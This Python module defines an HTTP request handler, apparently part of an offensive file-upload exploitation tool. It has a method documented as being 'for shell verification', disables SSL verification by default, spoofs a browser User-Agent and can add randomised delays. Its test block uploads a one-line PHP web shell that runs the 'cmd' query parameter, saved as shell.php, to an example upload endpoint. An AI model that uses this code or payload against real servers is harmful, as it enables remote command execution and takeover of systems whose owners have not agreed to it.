"""
HTTP Request Handler
Handles all HTTP requests with configurable options
"""

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from typing import Dict, Optional, Any
import time
import random


class RequestHandler:
    """Handle HTTP requests for file uploads"""
    
    def __init__(self, target_url: str, config: Dict[str, Any] = None):
        """
        Initialize request handler
        
        Args:
            target_url: Target upload URL
            config: Configuration dictionary
        """
        self.target_url = target_url
        self.config = config or {}
        self.session = self._create_session()
    
    def _create_session(self) -> requests.Session:
        """
        Create configured session with retry logic
        
        Returns:
            Configured requests session
        """
        session = requests.Session()
        
        # Configure retries
        retry_strategy = Retry(
            total=self.config.get('max_retries', 3),
            status_forcelist=[429, 500, 502, 503, 504],
            backoff_factor=1
        )
        
        adapter = HTTPAdapter(max_retries=retry_strategy)
        session.mount("http://", adapter)
        session.mount("https://", adapter)
        
        # Set default headers
        session.headers.update({
            'User-Agent': self.config.get('user_agent', 
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
        })
        
        return session
    
    def upload_file(self, 
                    file_data: bytes, 
                    filename: str,
                    param_name: str = 'file',
                    content_type: Optional[str] = None,
                    extra_data: Optional[Dict] = None,
                    extra_headers: Optional[Dict] = None) -> requests.Response:
        """
        Upload file with specified parameters
        
        Args:
            file_data: File content as bytes
            filename: Filename to use
            param_name: Form parameter name for file
            content_type: MIME type to set
            extra_data: Additional form data
            extra_headers: Additional headers
            
        Returns:
            Response object
        """
        # Prepare file data
        if content_type:
            files = {param_name: (filename, file_data, content_type)}
        else:
            files = {param_name: (filename, file_data)}
        
        # Prepare form data
        data = extra_data or {}
        
        # Prepare headers
        headers = extra_headers or {}
        
        # Add delay if configured
        delay = self.config.get('delay_between_requests', 0)
        if delay > 0:
            if self.config.get('random_delay', False):
                delay = random.uniform(delay * 0.5, delay * 1.5)
            time.sleep(delay)
        
        # Send request
        try:
            response = self.session.post(
                self.target_url,
                files=files,
                data=data,
                headers=headers,
                timeout=self.config.get('timeout', 30),
                verify=self.config.get('verify_ssl', False),
                allow_redirects=True
            )
            return response
        except requests.exceptions.RequestException as e:
            # Create a fake response for errors
            response = requests.Response()
            response.status_code = 0
            response._content = str(e).encode()
            return response
    
    def test_url_access(self, url: str, params: Optional[Dict] = None) -> requests.Response:
        """
        Test access to a URL (for shell verification)
        
        Args:
            url: URL to access
            params: Query parameters
            
        Returns:
            Response object
        """
        try:
            response = self.session.get(
                url,
                params=params,
                timeout=self.config.get('execution_test', {}).get('timeout', 10),
                verify=self.config.get('verify_ssl', False),
                allow_redirects=True
            )
            return response
        except requests.exceptions.RequestException as e:
            response = requests.Response()
            response.status_code = 0
            response._content = str(e).encode()
            return response
    
    def set_custom_headers(self, headers: Dict[str, str]):
        """
        Update session headers
        
        Args:
            headers: Headers to add/update
        """
        self.session.headers.update(headers)
    
    def set_proxy(self, proxy_url: str):
        """
        Set proxy for requests
        
        Args:
            proxy_url: Proxy URL (http://host:port)
        """
        self.session.proxies.update({
            'http': proxy_url,
            'https': proxy_url
        })
    
    def set_cookie(self, name: str, value: str):
        """
        Set cookie
        
        Args:
            name: Cookie name
            value: Cookie value
        """
        self.session.cookies.set(name, value)
    
    def get_response_info(self, response: requests.Response) -> Dict[str, Any]:
        """
        Extract information from response
        
        Args:
            response: Response object
            
        Returns:
            Dictionary with response info
        """
        return {
            'status_code': response.status_code,
            'headers': dict(response.headers),
            'content': response.text,
            'url': response.url,
            'elapsed': response.elapsed.total_seconds() if hasattr(response, 'elapsed') else 0,
            'size': len(response.content)
        }


if __name__ == "__main__":
    # Test the handler
    handler = RequestHandler("http://example.com/upload")
    
    test_file = b"<?php system($_GET['cmd']); ?>"
    response = handler.upload_file(test_file, "shell.php")
    
    info = handler.get_response_info(response)
    print(f"Status: {info['status_code']}")
    print(f"URL: {info['url']}")
    print(f"Size: {info['size']} bytes")